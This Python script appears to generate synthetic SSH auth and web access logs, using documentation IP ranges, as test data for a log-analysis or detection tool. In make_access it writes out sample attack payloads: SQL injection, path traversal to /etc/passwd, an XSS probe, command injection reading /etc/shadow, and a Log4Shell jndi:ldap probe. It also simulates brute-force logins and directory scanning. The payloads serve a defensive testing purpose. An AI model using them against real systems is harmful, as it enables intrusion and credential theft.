"""Generate realistic sample logs with a few attacks mixed into normal traffic.

    python samples/generate.py

Writes samples/auth.log and samples/access.log. Output is deterministic (fixed seed),
and only documentation IP ranges (RFC 5737) are used.
"""

from __future__ import annotations

import random
from datetime import datetime, timedelta
from pathlib import Path

OUT = Path(__file__).parent
rng = random.Random(42)
START = datetime(2026, 11, 28, 8, 0, 0)

USERS = ["admin", "root", "test", "oracle", "ubuntu", "postgres", "git", "deploy", "user", "guest", "ftp", "pi"]
BROWSERS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148",
]
PAGES = ["/", "/about", "/blog", "/blog/post-1", "/blog/post-2", "/contact", "/static/app.js", "/static/style.css", "/api/items?page=2"]


def syslog(t: datetime, msg: str) -> str:
    return f"{t:%b} {t.day:2d} {t:%H:%M:%S} web-01 sshd[{rng.randint(1000, 65000)}]: {msg}"


def make_auth() -> list[tuple[datetime, str]]:
    lines = []
    t = START
    # normal logins during the day
    for _ in range(30):
        t += timedelta(minutes=rng.randint(5, 25))
        lines.append((t, syslog(t, "Accepted publickey for deploy from 198.51.100.10 port 50122 ssh2: ED25519 SHA256:abc")))
    # a fast brute force with dictionary usernames
    t = START + timedelta(hours=2)
    for _ in range(120):
        t += timedelta(seconds=rng.uniform(0.5, 2.5))
        user = rng.choice(USERS)
        if rng.random() < 0.4:
            lines.append((t, syslog(t, f"Invalid user {user} from 203.0.113.66 port {rng.randint(30000, 60000)}")))
        lines.append((t, syslog(t, f"Failed password for {'invalid user ' if user not in ('root', 'admin') else ''}{user} from 203.0.113.66 port {rng.randint(30000, 60000)} ssh2")))
    # slow attacker that eventually gets in
    t = START + timedelta(hours=5)
    for i in range(9):
        t += timedelta(minutes=3)
        lines.append((t, syslog(t, f"Failed password for admin from 192.0.2.77 port {41000 + i} ssh2")))
    t += timedelta(minutes=2)
    lines.append((t, syslog(t, "Accepted password for admin from 192.0.2.77 port 41010 ssh2")))
    # one user mistypes the password twice: should NOT be flagged
    t = START + timedelta(hours=6)
    lines.append((t, syslog(t, "Failed password for maga from 198.51.100.23 port 51000 ssh2")))
    lines.append((t + timedelta(seconds=8), syslog(t + timedelta(seconds=8), "Failed password for maga from 198.51.100.23 port 51001 ssh2")))
    lines.append((t + timedelta(seconds=15), syslog(t + timedelta(seconds=15), "Accepted password for maga from 198.51.100.23 port 51002 ssh2")))
    return lines


def combined(t: datetime, ip: str, method: str, path: str, status: int, ua: str) -> str:
    return f'{ip} - - [{t:%d/%b/%Y:%H:%M:%S} +0400] "{method} {path} HTTP/1.1" {status} {rng.randint(200, 9000)} "-" "{ua}"'


def make_access() -> list[tuple[datetime, str]]:
    lines = []
    t = START
    visitors = [f"198.51.100.{i}" for i in range(30, 80)]
    for _ in range(1500):
        t += timedelta(seconds=rng.uniform(1, 25))
        lines.append((t, combined(t, rng.choice(visitors), "GET", rng.choice(PAGES), 200, rng.choice(BROWSERS))))

    # directory scanner
    t = START + timedelta(hours=1)
    for word in ["admin", "backup", "old", "test", "dev", "api/v0", "config", "db", "tmp", "private", "secret", "cgi-bin",
                 "uploads", "files", "logs", "install", "setup", "panel", "cp", "dashboard", "console", "shell"]:
        t += timedelta(seconds=1)
        lines.append((t, combined(t, "203.0.113.200", "GET", f"/{word}/", 404, "gobuster/3.6")))
    for path in ["/.env", "/.git/config", "/wp-config.php.bak", "/phpinfo.php", "/backup.zip"]:
        t += timedelta(seconds=1)
        lines.append((t, combined(t, "203.0.113.200", "GET", path, 404, "gobuster/3.6")))

    # injection attempts
    t = START + timedelta(hours=3)
    attacks = [
        "/search?q=%27%20OR%201%3D1--",
        "/item?id=5%20UNION%20SELECT%20username,password%20FROM%20users",
        "/page?file=../../../../etc/passwd",
        "/comment?text=%3Cscript%3Ealert(1)%3C/script%3E",
        "/ping?host=127.0.0.1;cat%20/etc/shadow",
    ]
    for path in attacks:
        t += timedelta(seconds=4)
        lines.append((t, combined(t, "192.0.2.150", "GET", path, 400, "sqlmap/1.8.11#stable (https://sqlmap.org)")))
    t += timedelta(seconds=4)
    lines.append((t, combined(t, "192.0.2.150", "GET", "/report?id=1%20AND%20SLEEP(5)", 200, "Mozilla/5.0")))

    # log4shell probe
    t = START + timedelta(hours=4)
    lines.append((t, combined(t, "203.0.113.9", "GET", "/?x=${jndi:ldap://203.0.113.9:1389/a}", 404, "Mozilla/5.0")))

    # aggressive crawler: rate spike
    t = START + timedelta(hours=7)
    for _ in range(400):
        t += timedelta(seconds=0.12)
        lines.append((t, combined(t, "198.51.100.250", "GET", rng.choice(PAGES), 200, "Mozilla/5.0 (compatible; FastBot/1.0)")))
    return lines


def write(name: str, lines: list[tuple[datetime, str]]) -> None:
    lines.sort(key=lambda x: x[0])
    (OUT / name).write_text("\n".join(l for _, l in lines) + "\n", encoding="utf-8")
    print(f"{name}: {len(lines)} lines")


if __name__ == "__main__":
    write("auth.log", make_auth())
    write("access.log", make_access())
